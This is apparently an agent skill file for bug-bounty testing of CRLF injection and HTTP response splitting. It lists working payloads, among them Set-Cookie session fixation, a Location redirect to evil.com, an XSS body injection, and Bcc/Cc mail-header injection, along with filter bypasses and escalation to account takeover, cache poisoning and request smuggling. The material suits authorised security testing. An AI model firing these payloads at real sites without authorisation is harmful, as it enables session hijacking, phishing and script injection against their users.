---
name: crlf-injection
description: "CRLF injection / HTTP response splitting. Use when input is reflected into a response header (Location, Set-Cookie) and %0d%0a isn't stripped."
metadata:
  user-invocable: "true"
---

# CRLF Injection

## Shortcut
On any param reflected into a response header (redirect `Location`, `Set-Cookie`, custom headers), inject `%0d%0a` + your own header. If it splits, you can set cookies (session fixation), inject a body (XSS), add a `Location` (open redirect), or poison a cache. Confirm by seeing your injected header in the raw response.

## Detection
- Inject `%0d%0aX-CRLF-Test:injected` into the param and read the answer with `curl -si`: the new header stands on a line of its own, above the empty line. osm proves it: load "proofs", prove_injection kind header, with {{osm}} after the value.

## Payloads
Header / cookie injection (session fixation):
```
param=val%0d%0aSet-Cookie:%20sessionid=attacker
```
Open redirect:
```
param=val%0d%0aLocation:%20https://evil.com
```
Body injection -> XSS (the empty line ends the headers, the rest is the page):
```
%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<svg%20onload=alert(document.domain)>
```
A browser shows no body for a 3xx with a good `Location`. There the break must come before `Location`, or `Location` must be empty (Chrome then shows the body).

Mail headers (contact, invite, share and "send to a friend" forms: name, subject or sender goes into a mail's header):
```
subject=Hello%0d%0aBcc:%20second-address-of-yours@example.com
email=first@example.com%0aCc:second@example.com
```
Proof: the mail arrives at your second address too. Only addresses of yours, one mail per try. JSON bodies: `\r\n` in the string.

## Bypasses
- `%0d%0a` filtered: `%0a` alone (many stacks take it), `%0d` alone, `%250d%250a` (decoded twice), `%23%0d%0a`.
- A server that cuts each character down to its low byte turns `嘊` (U+560A, `%E5%98%8A`) into LF and `嘍` (U+560D, `%E5%98%8D`) into CR:
```
%E5%98%8A%E5%98%8DSet-Cookie:%20x=1
```

## Escalation & Impact
- Set-Cookie -> session fixation -> ATO. Injected body -> reflected XSS -> session theft.
- `Location` injection -> open redirect/phishing; with cache poisoning, persist the XSS/redirect for all users.
- Also enables HTTP request splitting on HTTP/2 downgrades (chain into smuggling).

## Proof
- The `curl -si` output with your header on its own line; for XSS the script ran in a browser. One harmless header is enough.
- Don't poison a shared cache: add a parameter nobody uses to the address (web-cache-deception).

## Do not report
- `%0d%0a` still encoded in the header, or your text in the body (that may be xss).
- A 400 or 500 after the line break: most servers and frameworks refuse it today, and that is the refusal.

## Tools
- Burp Repeater (view raw response), Collaborator for cache-poisoning confirmation.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CRLF%20Injection
- https://owasp.org/www-community/vulnerabilities/CRLF_Injection
